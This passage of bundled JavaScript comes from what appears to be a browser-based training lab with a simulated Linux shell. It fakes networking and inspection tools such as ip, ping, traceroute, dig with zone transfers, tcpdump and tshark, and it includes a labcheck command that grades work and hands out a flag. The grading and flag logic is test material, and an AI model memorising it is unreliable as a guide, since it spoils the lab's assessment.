          changed();
          x.w.emit("net", { host: h2.name });
          return;
        }
        if (br) {
          x.out(`${pad("lo", 17)}${pad("UNKNOWN", 15)}127.0.0.1/8
`);
          h2.nics.forEach((n) => x.out(`${pad(n.dev, 17)}${pad(n.up ? "UP" : "DOWN", 15)}${n.addrs.map((q) => `${q.ip}/${q.plen}`).join(" ")}
`));
          return;
        }
        x.out("1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 state UNKNOWN\n    inet 127.0.0.1/8 scope host lo\n");
        h2.nics.forEach((n, k) => x.out(`${k + 2}: ${n.dev}: <BROADCAST,MULTICAST${n.up ? ",UP,LOWER_UP" : ""}> mtu 1500 state ${n.up ? c.green("UP") : c.red("DOWN")}
    link/ether ${c.yellow(n.mac)} brd ff:ff:ff:ff:ff:ff
${n.addrs.map((q) => `    inet ${c.cyan(q.ip)}/${q.plen} brd ${cidr(`${q.ip}/${q.plen}`).bcast} scope global ${n.dev}
`).join("")}`));
        return;
      }
      if (is("route")) {
        if (act === "get") {
          const d = x.w.resolve(r[0], h2);
          if (!d) throw E2(`Error: any valid prefix is expected rather than "${r[0] || ""}".`);
          if (h2.ips.includes(d)) return x.out(`local ${d} dev lo src ${d}
`);
          const q = x.w.routed ? x.w.route(h2, d) : { via: h2.ips.some((i) => net24(i) === net24(d)) ? null : `${net24(h2.ips[0])}.1`, dev: "eth0", src: x.w.srcIp(h2, d) };
          if (!q) throw E2(RT + "Network is unreachable", 2);
          return x.out(`${d}${q.via ? ` via ${q.via}` : ""} dev ${q.dev} src ${q.src}
`);
        }
        if (["add", "del", "replace"].includes(act)) {
          needRoot(x);
          const dst = r[0] === "default" ? "0.0.0.0/0" : r[0], k = cidr(dst || ""), via = argAfter(r, "via");
          let dev = argAfter(r, "dev");
          if (!k) throw E2(`Error: any valid prefix is expected rather than "${r[0] || ""}".`);
          const key = `${k.net}/${k.plen}`;
          if (r[0].includes("/") && k.net !== k.ip) throw E2("Error: Invalid prefix for given prefix length.");
          const at = h2.rt.findIndex((q) => q.dst === key && (!via || act === "replace" || q.via === via));
          if (act === "del") {
            if (at < 0) throw E2(RT + "No such process", 2);
            h2.rt.splice(at, 1);
          } else {
            if (!via && !dev) throw E2("usage: ip route add NETWORK/PREFIX via GATEWAY");
            if (via) {
              if (!validIp(via)) throw E2(`Error: inet address is expected rather than "${via}".`);
              const on = h2.nics.find((n) => n.up && n.addrs.some((q) => cidr(`${via}/${q.plen}`).net === cidr(`${q.ip}/${q.plen}`).net));
              if (!on) throw E2("Error: Nexthop has invalid gateway.", 2);
              dev = on.dev;
            } else nicOf(x, dev);
            if (at >= 0) {
              if (act === "add") throw E2(RT + "File exists", 2);
              h2.rt.splice(at, 1);
            } else if (act === "add" && h2.rt.some((q) => q.dst === key)) throw E2(RT + "File exists", 2);
            h2.rt.push({ dst: key, via, dev });
          }
          x.w.emit("hosts");
          x.w.emit("net", { host: h2.name });
          return;
        }
        if (!x.w.routed) {
          h2.ips.forEach((i, k) => x.out(`${k ? "" : `default via ${net24(i)}.1 dev eth0
`}${net24(i)}.0/24 dev eth${k} proto kernel scope link src ${i}
`));
          return;
        }
        [...h2.rt].sort((p, q) => cidr(p.dst).plen - cidr(q.dst).plen).forEach((q) => x.out(`${q.dst === "0.0.0.0/0" ? "default" : q.dst}${q.via ? ` via ${q.via}` : ""} dev ${q.dev}
`));
        h2.nics.filter((n) => n.up).forEach((n) => n.addrs.forEach((q) => {
          const k = cidr(`${q.ip}/${q.plen}`);
          x.out(`${k.net}/${k.plen} dev ${n.dev} proto kernel scope link src ${q.ip}
`);
        }));
        return;
      }
      if (is("neighbour") || is("neighbor")) {
        if (["add", "replace", "change"].includes(act)) {
          needRoot(x);
          const m2 = argAfter(r, "lladdr"), dev = argAfter(r, "dev");
          if (!validIp(r[0]) || !/^([0-9a-f]{2}:){5}[0-9a-f]{2}$/i.test(m2 || "") || !dev) throw E2("usage: ip neigh replace ADDRESS lladdr MAC dev DEV nud permanent");
          nicOf(x, dev);
          h2.arp[r[0]] = { mac: m2.toLowerCase(), dev, perm: r.includes("permanent") || !r.includes("nud") };
          x.w.emit("net", { host: h2.name });
          return;
        }
        if (act === "del") {
          needRoot(x);
          if (!h2.arp[r[0]]) throw E2(RT + "No such file or directory", 2);
          delete h2.arp[r[0]];
          x.w.emit("net", { host: h2.name });
          return;
        }
        if (act === "flush") {
          needRoot(x);
          for (const k in h2.arp) if (!h2.arp[k].perm) delete h2.arp[k];
          return;
        }
        Object.entries(h2.arp).forEach(([ip, q]) => x.out(`${ip} dev ${q.dev} ${q.mac ? `lladdr ${c.yellow(q.mac)} ` : ""}${q.perm ? "PERMANENT" : q.mac ? "REACHABLE" : "FAILED"}
`));
        return;
      }
      throw E2(`Object "${obj2}" is unknown, try "ip addr", "ip link", "ip route" or "ip neigh".`);
    });
    def2("arp", (x) => {
      x.out(`${pad("Address", 20)} ${pad("HWtype", 7)} ${pad("HWaddress", 19)} Iface
`);
      Object.entries(x.h.arp).forEach(([ip, q]) => x.out(`${pad(ip, 20)} ${pad("ether", 7)} ${pad(q.mac || "(incomplete)", 19)} ${q.dev}
`));
    });
    def2("ipcalc", (x) => {
      let [a, m2] = x.args.filter((q) => q[0] !== "-");
      if (!a) throw E2("usage: ipcalc ADDRESS/PREFIX     for example: ipcalc 192.168.1.10/24");
      if (m2 && validIp(m2)) {
        const p = Array.from({ length: 33 }, (_, i) => i).find((i) => maskOf(i) === m2);
        if (p == null) throw E2(`ipcalc: bad netmask: ${m2}`);
        a += "/" + p;
      } else if (!a.includes("/")) a += "/24";
      const k = cidr(a);
      if (!k) throw E2(`ipcalc: bad address: ${a}`);
      const row = (n, v, ex = "") => x.out(`${pad(n + ":", 11)}${c.cyan(pad(v, 21))}${ex}
`);
      const bin = (ip) => {
        const b = ip.split(".").map((o) => (+o).toString(2).padStart(8, "0")).join("");
        const s2 = b.slice(0, k.plen) + " " + b.slice(k.plen);
        let n = 0;
        return c.dim([...s2].map((ch) => ch === " " ? " " : (n && n % 8 === 0 ? "." : "") + (n++, ch)).join(""));
      };
      row("Address", k.ip, bin(k.ip));
      row("Netmask", `${maskOf(k.plen)} = ${k.plen}`, bin(maskOf(k.plen)));
      x.out("=>\n");
      row("Network", `${k.net}/${k.plen}`, bin(k.net));
      row("HostMin", k.first);
      row("HostMax", k.last);
      row("Broadcast", k.bcast);
      row("Hosts/Net", k.hosts);
    });
    def2("ping", async (x) => {
      const { f: f2, _ } = opt2(x.args, "c W i");
      const t2 = _[0];
      if (!t2) throw E2("usage: ping [-c count] host");
      const w = x.w, ip = w.resolve(t2, x.h);
      if (!ip) throw E2(`ping: ${t2}: ${w.strictDns ? "Temporary failure in name resolution" : "Name or service not known"}`, 2);
      const self = ip === "127.0.0.1" || x.h.ips.includes(ip);
      let trip = null, up, ttl = 63, why = "";
      if (w.routed && !self) {
        trip = w.trip(x.h, ip, "icmp");
        up = trip.ok;
        ttl = 65 - trip.hops.length;
        if (!up && trip.at === x.h && trip.why === "noroute") throw E2("ping: connect: Network is unreachable", 2);
        if (!up) why = trip.why === "noroute" ? `From ${trip.hops.at(-1)?.ip} icmp_seq=# Destination Net Unreachable` : trip.why === "hostdown" ? `From ${trip.at === x.h ? trip.src : trip.hops.at(-1)?.ip} icmp_seq=# Destination Host Unreachable` : "";
      } else {
        const h2 = self ? x.h : w.byIp(ip);
        up = h2 && !h2.down && !h2.isolated && (h2 === x.h || x.h.ips.some((i) => w.routable(i, ip)));
        if (up && h2 !== x.h) w.learn(x.h, ip);
      }
      x.out(`PING ${t2} (${ip}) 56(84) bytes of data.
`);
      const n = +(f2.c || 1e6);
      let ok2 = 0, sent = 0;
      const src = self ? ip : trip?.src || w.srcIp(x.h, ip);
      const sum = () => x.out(`
--- ${t2} ping statistics ---
${sent} packets transmitted, ${ok2} received, ${sent ? Math.round(100 - ok2 / sent * 100) : 0}% packet loss
`);
      try {
        for (let i = 1; i <= n; i++) {
          await x.sleep(i === 1 ? 100 : 900);
          sent++;
          if (!self) w.pkt({ src, dst: ip, proto: "ICMP", info: `echo request, id 1, seq ${i}`, data: "abcdefghijklmnop" });
          if (up) {
            ok2++;
            x.out(`64 bytes from ${ip}: icmp_seq=${i} ttl=${ttl} time=${(0.3 + Math.random() + (trip?.hops.length || 0) * 0.4).toFixed(2)} ms
`);
            if (!self) w.pkt({ src: ip, dst: src, proto: "ICMP", info: `echo reply, id 1, seq ${i}`, data: "abcdefghijklmnop" });
          } else if (why) x.out(why.replace("#", i) + "\n");
        }
      } finally {
        sum();
      }
      return ok2 ? 0 : 1;
    });
    def2("traceroute tracepath mtr", async (x) => {
      const { _ } = opt2(x.args, "m w q");
      const t2 = _[0], w = x.w;
      if (!t2) throw E2("usage: traceroute host");
      const ip = w.resolve(t2, x.h);
      if (!ip) throw E2(`${t2}: Name or service not known`, 2);
      let T;
      if (w.routed) T = w.trip(x.h, ip, "icmp");
      else {
        const h2 = w.byIp(ip), ok2 = h2 && !h2.down && !h2.isolated && (h2 === x.h || x.h.ips.some((i) => w.routable(i, ip))), near = x.h.ips.some((i) => net24(i) === net24(ip));
        T = { ok: ok2, hops: [...near ? [] : [{ ip: `${net24(x.h.ips[0])}.1` }], ...ok2 ? [{ ip, host: h2 }] : []], why: "silent" };
      }
      if (!T.ok && T.why === "noroute" && T.at === x.h) throw E2("connect: Network is unreachable", 2);
      x.out(`traceroute to ${t2} (${ip}), 30 hops max, 60 byte packets
`);
      let n = 0;
      const ms = () => `${(0.3 + n * 0.5 + Math.random() * 0.3).toFixed(3)} ms`;
      for (const h2 of T.hops) {
        n++;
        await x.sleep(180);
        x.out(`${lpad(n, 2)}  ${h2.host ? h2.host.name : "_gateway"} (${h2.ip})  ${ms()}  ${ms()}  ${ms()}
`);
      }
      if (T.ok) return 0;
      n++;
      if (T.why === "noroute" && T.hops.length) {
        const h2 = T.hops.at(-1);
        x.out(`${lpad(n, 2)}  ${h2.host.name} (${h2.ip})  ${ms()} !N  ${ms()} !N  ${ms()} !N
`);
        return 1;
      }
      for (let i = 0; i < 3; i++, n++) {
        await x.sleep(500);
        x.out(`${lpad(n, 2)}  * * *
`);
      }
      x.out(c.dim("(no more answers, stopping early)\n"));
      return 1;
    });
    const TYPES = ["A", "AAAA", "CNAME", "MX", "TXT", "NS", "SOA", "PTR", "ANY", "AXFR"];
    def2("dig nslookup host", (x) => {
      const w = x.w, a = x.args.filter((q2) => q2[0] !== "+" && q2[0] !== "@" && q2 !== "-t"), at = x.args.find((q2) => q2[0] === "@")?.slice(1), rev = a.indexOf("-x");
      let type, n;
      const Z = w.zone || {};
      if (rev >= 0) {
        type = "PTR";
        n = a[rev + 1];
      } else {
        const p = a.filter((q2) => q2[0] !== "-");
        type = (p.find((q2) => TYPES.includes(q2.toUpperCase())) || "A").toUpperCase();
        n = p.find((q2) => !TYPES.includes(q2.toUpperCase()));
      }
      if (!n) throw E2(`usage: ${x.name} name [TYPE]`);
      n = n.replace(/\.$/, "");
      if (rev < 0 && isIp(n) && x.name !== "dig") type = "PTR";
      const conf = [...x.h.fs.read("/etc/resolv.conf").matchAll(/^\s*nameserver\s+(\S+)/gm)].map((m2) => m2[1]);
      const srv = at ? w.resolve(at, x.h) || w.dns[at] : conf.find((s2) => w.dnsUp(x.h, s2)) || conf[0];
      if (!srv || w.strictDns && !w.dnsUp(x.h, srv)) throw E2(`;; communications error to ${srv || at || "nameserver"}#53: timed out
;; no servers could be reached`, 9);
      const known2 = (k) => Z[k] || (w.dns[k] ? [["A", w.dns[k]]] : null);
      let R = [];
      if (type === "PTR") {
        const nm = Object.keys(Z).find((k) => (Z[k] || []).some((r) => r[0] === "A" && r[1] === n)) || Object.keys(w.dns).find((k) => w.dns[k] === n && k.includes("."));
        if (nm) R = [["PTR", nm + ".", n.split(".").reverse().join(".") + ".in-addr.arpa"]];
      } else if (type === "AXFR") R = w.axfr ? Object.entries(Z).filter(([k]) => k === n || k.endsWith("." + n)).flatMap(([k, v]) => v.map((r) => [r[0], r[1], k])) : [];
      else {
        let k = n;
        for (let i = 0; i < 6; i++) {
          const all = known2(k) || [];
          const hit = all.filter((r) => type === "ANY" || r[0] === type);
          R.push(...hit.map((r) => [r[0], r[1], k]));
          const cn = all.find((r) => r[0] === "CNAME");
          if (hit.length || !cn) break;
          R.push(["CNAME", cn[1], k]);
          k = cn[1];
        }
      }
      const src = w.srcIp(x.h, srv), sport2 = 4e4 + Math.floor(Math.random() * 2e4), id = 1e3 + Math.floor(Math.random() * 6e4);
      w.pkt({ src, dst: srv, sport: sport2, dport: 53, proto: "DNS", qname: n, qtype: type, info: `${id}+ ${type}? ${n}. (${n.length + 18})`, data: n });
      w.pkt({ src: srv, dst: src, sport: 53, dport: sport2, proto: "DNS", reply: true, qname: n, qtype: type, info: `${id} ${R.length}/0/0 ${R.map((r) => `${r[0]} ${r[1]}`).join(", ")}`, data: n });
      if (x.args.includes("+short")) return x.out(R.map((r) => r[1]).join("\n") + (R.length ? "\n" : ""));
      const q = type === "PTR" ? n.split(".").reverse().join(".") + ".in-addr.arpa" : n;
      const exists = !!known2(n) || type === "PTR";
      x.out(`;; QUESTION SECTION:
;${q}.		IN	${type}

`);
      if (!R.length) x.out(`;; status: ${type === "AXFR" ? "REFUSED (zone transfer not allowed)" : exists && type !== "PTR" ? `NOERROR, but the name has no ${type} record` : "NXDOMAIN (no such name)"}
`);
      else x.out(`;; ANSWER SECTION:
${R.map((r) => `${r[2] || n}.	300	IN	${r[0]}	${r[0] === "TXT" ? `"${r[1]}"` : r[1]}`).join("\n")}
`);
      x.out(`
;; SERVER: ${srv}#53
`);
      return R.length ? 0 : 1;
    });
    def2("getent", (x) => {
      const [db2, k] = x.args;
      if (db2 !== "hosts" && db2 !== "ahosts") {
        if (db2 === "passwd") {
          const l2 = x.fs.read("/etc/passwd").split("\n").filter((q) => q && (!k || q.split(":")[0] === k));
          if (!l2.length) return 2;
          return x.out(l2.join("\n") + "\n");
        }
        throw E2("usage: getent hosts NAME");
      }
      const ip = k && x.w.resolve(k, x.h);
      if (!ip) return 2;
      x.out(`${pad(ip, 15)} ${k}
`);
    });
    const load = (x, p) => {
      const P = readPcap(x.w, x.read(p));
      if (!P) throw E2(`${x.name}: ${p}: unknown file format (not a capture file)`);
      return P;
    };
    const printable = (s2) => s2.replace(/\r/g, "").replace(/[^\x20-\x7e\n\t]/g, ".");
    def2("tcpdump", async (x) => {
      const { f: f2, _ } = opt2(x.args, "i c w r s");
      if (!f2.r) x.root();
      const T = x.args.map((a) => a.match(/^-(t+)$|^-n*(t+)n*$/)).filter(Boolean).map((m2) => (m2[1] || m2[2]).length)[0] || 0;
      const keep2 = tryf(() => bpf(_.join(" "), (v) => isIp(v) ? v : x.w.resolve(v, x.h)));
      const max = +(f2.c || 1e9);
      let prev = null, first = null, n = 0;
      const got = [];
      const show2 = (p) => {
        n++;
        if (f2.w) {
          got.push(p);
          return;
        }
        const d = p.t - (prev ?? p.t);
        prev = p.t;
        first ??= p.t;
        const el2 = T === 5 ? p.t - first : d;
        const ts = T === 1 ? "" : T === 2 ? `${(p.t / 1e3).toFixed(6)} ` : T >= 3 && T !== 4 ? ` ${String(Math.floor(el2 / 36e5)).padStart(2, "0")}:${String(Math.floor(el2 / 6e4) % 60).padStart(2, "0")}:${String(Math.floor(el2 / 1e3) % 60).padStart(2, "0")}.${String(Math.round(el2 % 1e3 * 1e3)).padStart(6, "0")} ` : `${stamp(p.t)} `;
        x.out(`${ts}${fmtPkt(p)}
`);
        if ((f2.A || f2.X) && (p.data || "").length && plenOf(p)) x.out(printable(p.data).replace(/\n*$/, "") + "\n\n");
      };
      if (f2.r) {
        x.err(`reading from file ${f2.r}, link-type EN10MB (Ethernet)
`);
        for (const p of load(x, f2.r)) {
          if (n >= max) break;
          if (keep2(p)) show2(p);
        }
        if (f2.w) x.write(f2.w, packPcap(x.w, got));
        return 0;
      }
      x.err(`${f2.w ? "tcpdump: " : ""}listening on ${f2.i || "eth0"}, link-type EN10MB (Ethernet)
`);
      let at = x.w.seq;
      x.w.emit("listen", { sniff: true });
      try {
        while (n < max) {
          await x.sleep(150);
          const P = x.w.packets;
          for (const p of P) {
            if (p.no <= at || n >= max) continue;
            at = p.no;
            if (![p.src, p.dst].some((i) => x.h.ips.includes(i)) || !keep2(p)) continue;
            show2(p);
          }
        }
      } finally {
        if (f2.w) x.write(f2.w, packPcap(x.w, got));
        x.err(`${n} packet${n === 1 ? "" : "s"} captured
`);
      }
    });
    def2("tshark", (x) => {
      const f2 = { e: [], z: [] };
      for (let i = 0; i < x.args.length; i++) {
        const a = x.args[i];
        if (a === "-e" || a === "-z") f2[a[1]].push(x.args[++i]);
        else if (["-r", "-Y", "-T", "-c"].includes(a)) f2[a[1]] = x.args[++i];
        else if (a === "-q" || a === "-n") f2[a[1]] = true;
        else throw E2(`tshark: option not available here: ${a}`);
      }
      if (!f2.r) throw E2('usage: tshark -r FILE [-Y "filter"] [-T fields -e FIELD ...] [-q -z conv,ip]\nThis tshark reads capture files. For live traffic use tcpdump.');
      const all = load(x, f2.r);
      let P = all;
      if (f2.Y) {
        const k = tryf(() => displayFilter(f2.Y));
        P = tryf(() => all.filter((p) => k(p, all)));
      }
      if (f2.c) P = P.slice(0, +f2.c);
      for (const z of f2.z) {
        const m2 = z.match(/^follow,tcp,ascii,(\d+)$/);
        if (m2) {
          const key = [...streamsOf(all)].find(([, i]) => i === +m2[1])?.[0];
          if (!key) throw E2(`tshark: there is no TCP stream ${m2[1]}`);
          const S = all.filter((p) => l4(p) === "tcp" && streamKey(p) === key);
          const a = S[0];
          x.out(`===================================================================
Follow: tcp,ascii
Node 0: ${a.src}:${a.sport}
Node 1: ${a.dst}:${a.dport}
`);
          S.filter((p) => p.data && plenOf(p)).forEach((p) => x.out((p.src === a.src ? c.red : c.blue)(printable(p.data)) + "\n"));
          x.out("===================================================================\n");
        } else if (z === "conv,ip" || z === "conv,tcp") {
          const G = /* @__PURE__ */ new Map();
          for (const p of P) {
            if (p.proto === "ARP" || z === "conv,tcp" && l4(p) !== "tcp") continue;
            const A = z === "conv,tcp" ? [`${p.src}:${p.sport}`, `${p.dst}:${p.dport}`] : [p.src, p.dst];
            const k = [...A].sort().join("|"), g = G.get(k) || { a: A[0], b: A[1], n: 0, by: 0, t0: p.t, t1: p.t };
            g.n++;
            g.by += plenOf(p) + 54;
            g.t1 = p.t;
            G.set(k, g);
          }
          x.out(`${pad("Conversation", 46)} ${lpad("Frames", 7)} ${lpad("Bytes", 9)} ${lpad("Duration", 10)}
`);
          [...G.values()].sort((p, q) => q.n - p.n).forEach((g) => x.out(`${pad(`${pad(g.a, 21)} <-> ${g.b}`, 46)} ${lpad(g.n, 7)} ${lpad(g.by, 9)} ${lpad(((g.t1 - g.t0) / 1e3).toFixed(1) + " s", 10)}
`));
        } else if (z === "io,phs") {
          const G = {};
          for (const p of P) {
            G[p.proto] ??= [0, 0];
            G[p.proto][0]++;
            G[p.proto][1] += plenOf(p) + 54;
          }
          x.out("Protocol   Frames     Bytes\n");
          Object.entries(G).sort((p, q) => q[1][0] - p[1][0]).forEach(([k, v]) => x.out(`${pad(k, 10)} ${lpad(v[0], 6)} ${lpad(v[1], 9)}
`));
        } else throw E2(`tshark: -z ${z} is not available here. Try conv,ip  conv,tcp  io,phs  or  follow,tcp,ascii,0`);
      }
      if (f2.q || f2.z.length) return 0;
      if (f2.T === "fields") {
        if (!f2.e.length) throw E2('tshark: "-T fields" needs at least one -e FIELD');
        for (const e of f2.e) if (!TSHARK_FIELDS[e]) throw E2(`tshark: unknown field "${e}". Known: ${Object.keys(TSHARK_FIELDS).join(", ")}`);
        P.forEach((p) => x.out(f2.e.map((e) => TSHARK_FIELDS[e](p, all)).join("	") + "\n"));
        return 0;
      }
      P.forEach((p) => x.out(tsharkLine(p, all) + "\n"));
    });
    def2("answer", (x) => {
      const v = x.args.join(" ").trim();
      if (!v) throw E2("usage: answer YOUR ANSWER");
      const r = x.w.emit("answer", { v, reply: null });
      if (!r.reply) {
        x.out("There is no open question right now.\n");
        return 1;
      }
      x.out((r.reply.ok ? c.green : c.red)(r.reply.msg) + "\n");
      return r.reply.ok ? 0 : 1;
    }, { builtin: 1 });
    def2("labcheck", async (x) => {
      const m2 = x.w._mission;
      if (!m2?.audit) throw E2("labcheck: this lab has nothing to check");
      x.out("Checking your work...\n");
      await x.sleep(400);
      const R = await m2.audit(x.w);
      R.forEach(([ok2, t2]) => x.out(`${ok2 ? c.green("[ ok ]") : c.red("[fail]")} ${t2}
`));
      if (!R.every((r) => r[0])) {
        x.out(`
${R.filter((r) => !r[0]).length} item(s) still open.
`);
        return 1;
      }
      x.out(`
Everything passes. Your flag: ${m2._flag}
`);
    }, { builtin: 1 });
    void numIp;
    void md52;
    void strip;
  }

  // src/engine/commands.js
  var COMMANDS = {};
  var def = (names2, run, o = {}) => names2.split(" ").forEach((n) => {
    COMMANDS[n] = { run, ...o };
  });
  var E = (m2, code3) => new ShErr(m2, code3);
  function opt(args, val = "") {
    const V = new Set(val.split(" ")), f2 = {}, _ = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i];
      if (a === "--") {
        _.push(...args.slice(i + 1));
        break;
      }
      if (a.startsWith("--")) {
        const [k, v] = a.slice(2).split(/=(.*)/s);
        f2[k] = v ?? (V.has(k) ? args[++i] : true);
      } else if (a.length > 1 && a[0] === "-") {
        if (V.has(a.slice(1))) {
          f2[a.slice(1)] = args[++i];
          continue;
        }
        for (let j = 1; j < a.length; j++) {
          if (V.has(a[j])) {
            f2[a[j]] = a.slice(j + 1) || args[++i];
            break;
          }
          f2[a[j]] = true;
        }
      } else _.push(a);
    }
    return { f: f2, _ };
  }
  var lines = (s2) => {
    const a = s2.split("\n");
    if (a[a.length - 1] === "") a.pop();
    return a;
  };
  var bre = (s2) => s2.replace(/\\([|+?(){}])|([|+?(){}])/g, (_, a, b) => a ? a : "\\" + b);
  var rx = (s2, fl) => {
    try {
      return new RegExp(s2.replace(/\[\[:digit:\]\]/g, "\\d").replace(/\[\[:space:\]\]/g, "\\s").replace(/\[\[:alpha:\]\]/g, "[A-Za-z]"), fl);
    } catch {
      throw E(`invalid regular expression: ${s2}`);
    }
  };
  def("cd", (x) => {
    const p = x.args[0] === "-" ? x.sh.f.old || x.sh.f.cwd : x.path(x.args[0] || "~"), n = x.fs.get(p);
    if (!n) throw E(`bash: cd: ${x.args[0]}: No such file or directory`);
    if (n.type !== "d") throw E(`bash: cd: ${x.args[0]}: Not a directory`);
    if (!x.fs.can(x.u, p, "x")) throw E(`bash: cd: ${x.args[0]}: Permission denied`);
    x.sh.f.old = x.sh.f.cwd;
    x.sh.f.cwd = p;
  }, { builtin: 1 });
  def("pwd", (x) => x.out(x.sh.f.cwd + "\n"), { builtin: 1 });
  def("echo", (x) => {
    let a = x.args, n = false, e = false;
    while (/^-[ne]+$/.test(a[0] || "")) {
      n ||= a[0].includes("n");
      e ||= a[0].includes("e");
      a = a.slice(1);
    }
    let s2 = a.join(" ");
    if (e) s2 = s2.replace(/\\n/g, "\n").replace(/\\t/g, "	");
    x.out(s2 + (n ? "" : "\n"));
  }, { builtin: 1 });
  def("printf", (x) => {
    let [fmt, ...a] = x.args;
    if (fmt == null) throw E("printf: usage: printf format [arguments]");
    fmt = fmt.replace(/\\n/g, "\n").replace(/\\t/g, "	");
    let i = 0;
    x.out(fmt.replace(/%%|%[-0-9.]*[sdxi]/g, (m2) => {
      if (m2 === "%%") return "%";
      const v = a[i++] ?? "";
      return /[dxi]$/.test(m2) ? m2.endsWith("x") ? (parseInt(v) || 0).toString(16) : String(parseInt(v) || 0) : v;
    }));
  }, { builtin: 1 });
  def("export", (x) => {
    for (const a of x.args) {
      const [k, v] = a.split(/=(.*)/s);
      x.sh.f.env[k] = v ?? "";
    }
  }, { builtin: 1 });
  def("env", (x) => x.out(Object.entries(x.sh.f.env).map((e) => e.join("=")).join("\n") + "\n"), { builtin: 1 });
  def("history", (x) => x.out(x.sh.hist.map((l2, i) => `${lpad(i + 1, 5)}  ${l2}`).join("\n") + "\n"), { builtin: 1 });
  def("exit logout", (x) => {
    if (x.sh.frames.length > 1) {
      const f2 = x.sh.frames.pop();
      if (f2.pid) {
        f2.h.procs = f2.h.procs.filter((p) => p.pid !== f2.pid);
        f2.h.conns = f2.h.conns.filter((k) => k.pid !== f2.pid);
        f2.h.sessions = f2.h.sessions.filter((k) => k.pid !== f2.pid);
      }
      if (f2.via === "ssh") x.out(`logout
Connection to ${f2.h.name} closed.
`);
    } else x.out(c.dim("This is your base shell. Close the window to end it.\n"));
  }, { builtin: 1 });
  def("clear", (x) => x.io.clear?.(), { builtin: 1 });
  def("true", () => 0, { builtin: 1 });
  def("false", () => 1, { builtin: 1 });
  def("type which", (x) => {
    let r = 0;
    for (const a of x.args) {
      if (COMMANDS[a]?.builtin) x.out(`${a}: shell builtin
`);
      else if (x.fs.get("/usr/bin/" + a)) x.out(`/usr/bin/${a}
`);
      else {
        x.err(`${a} not found
`);
        r = 1;
      }
    }
    return r;
  }, { builtin: 1 });
  def("for while if function", () => {
    throw E("bash: loops and conditionals are not part of this simulated shell. Pipes, &&, ||, ; and $( ) work.", 2);
  }, { builtin: 1 });
  def("help", (x) => {
    const g = {};
    for (const [k, v] of Object.entries(MAN)) if (COMMANDS[k] && (COMMANDS[k].builtin || x.fs.get("/usr/bin/" + k))) (g[v.g] ??= []).push(k);
    x.out("Commands on this machine. " + c.dim('Use "man <command>" for usage and examples.') + "\n\n");
    for (const [k, v] of Object.entries(g)) x.out(`${c.blue(pad(k, 14))}${v.sort().join("  ")}
`);
  }, { builtin: 1 });
  def("man", (x) => {
    const m2 = MAN[x.args[0]];
    if (!m2) throw E(x.args[0] ? `No manual entry for ${x.args[0]}` : "What manual page do you want? Try: man nmap", 16);
    x.out(`${c.bold("NAME")}
    ${x.args[0]} - ${m2.d}

${c.bold("USAGE")}
    ${m2.u}

${m2.o ? `${c.bold("OPTIONS")}
${m2.o.map((l2) => "    " + l2).join("\n")}

` : ""}${c.bold("EXAMPLES")}
${m2.e.map((l2) => "    " + c.cyan(l2)).join("\n")}
`);
  }, { builtin: 1 });
  def("ls", (x) => {
    const { f: f2, _ } = opt(x.args), multi = _.length > 1;
    let rc = 0;
    for (const a of _.length ? _ : ["."]) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) {
        x.err(`ls: cannot access '${a}': No such file or directory
`);
        rc = 2;
        continue;
      }
      let rows2;
      if (n.type === "d" && !f2.d) {
        if (!x.fs.can(x.u, p, "r")) {
          x.err(`ls: cannot open directory '${a}': Permission denied
`);
          rc = 2;
          continue;
        }
        rows2 = x.fs.list(p).filter((k) => f2.a || f2.A || k[0] !== ".").map((k) => [k, x.fs.get((p === "/" ? "" : p) + "/" + k)]);
        if (f2.a) rows2.unshift([".", n], ["..", x.fs.get(dirname(p)) || n]);
      } else rows2 = [[a, n]];
      if (f2.t) rows2.sort((q, r) => r[1].mtime - q[1].mtime);
      const col2 = ([k, m2]) => m2.type === "d" ? c.blue(k) : m2.mode & 2048 ? c.red(k) : m2.mode & 73 ? c.green(k) : k;
      if (multi && n.type === "d") x.out(`${a}:
`);
      if (f2.l) {
        if (n.type === "d") x.out(`total ${rows2.length * 4}
`);
        const w = Math.max(4, ...rows2.map((r) => String((r[1].content || "").length).length));
        for (const r of rows2) x.out(`${modeStr(r[1])} 1 ${pad(r[1].owner, 8)} ${pad(r[1].group, 8)} ${lpad(r[1].type === "d" ? 4096 : r[1].content.length, w)} ${lsDate(r[1].mtime)} ${col2(r)}
`);
      } else if (rows2.length) x.out(rows2.map(col2).join(x.tty && !f2[1] ? "  " : "\n") + "\n");
    }
    return rc;
  });
  def("cat", (x) => {
    if (!x.args.length) return x.out(x.stdin ?? "");
    const { f: f2, _ } = opt(x.args);
    let rc = 0;
    for (const a of _) {
      try {
        let s2 = x.read(a);
        if (f2.n) s2 = lines(s2).map((l2, i) => `${lpad(i + 1, 6)}  ${l2}`).join("\n") + "\n";
        x.out(s2.endsWith("\n") || !s2 || !x.tty ? s2 : s2 + "\n");
      } catch (e) {
        x.err(e.message + "\n");
        rc = 1;
      }
    }
    return rc;
  });
  def("less more", (x) => x.out(x.input(x.args)));
  def("head", (x) => {
    const { f: f2, _ } = opt(x.args.map((a) => a.replace(/^-(\d+)$/, "-n$1")), "n");
    x.out(lines(x.input(_)).slice(0, +(f2.n || 10)).join("\n") + "\n");
  });
  def("tail", async (x) => {
    const { f: f2, _ } = opt(x.args.map((a) => a.replace(/^-(\d+)$/, "-n$1").replace(/^-(\d+)f$/, "-n$1")), "n");
    const n = String(f2.n || 10);
    const L2 = lines(x.input(_));
    const s2 = n[0] === "+" ? L2.slice(+n - 1) : L2.slice(-n);
    if (s2.length) x.out(s2.join("\n") + "\n");
    if ((f2.f || f2.F) && _.length) {
      const p = x.path(_[0]);
      let at = x.fs.read(p).length;
      for (; ; ) {
        await x.sleep(300);
        const t2 = x.fs.read(p);
        if (t2.length > at) x.out(t2.slice(at));
        at = t2.length;
      }
    }
  });
  def("grep egrep", (x) => {
    const { f: f2, _ } = opt(x.args, "e A B m");
    let pat = f2.e ?? _.shift();
    if (pat == null) throw E("usage: grep [OPTION]... PATTERN [FILE]...", 2);
    if (f2.F) pat = pat.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    else if (!f2.E && !f2.P && x.name !== "egrep") pat = bre(pat);
    if (f2.w) pat = `\\b(?:${pat})\\b`;
    const re = rx(pat, "g" + (f2.i ? "i" : ""));
    let files = _;
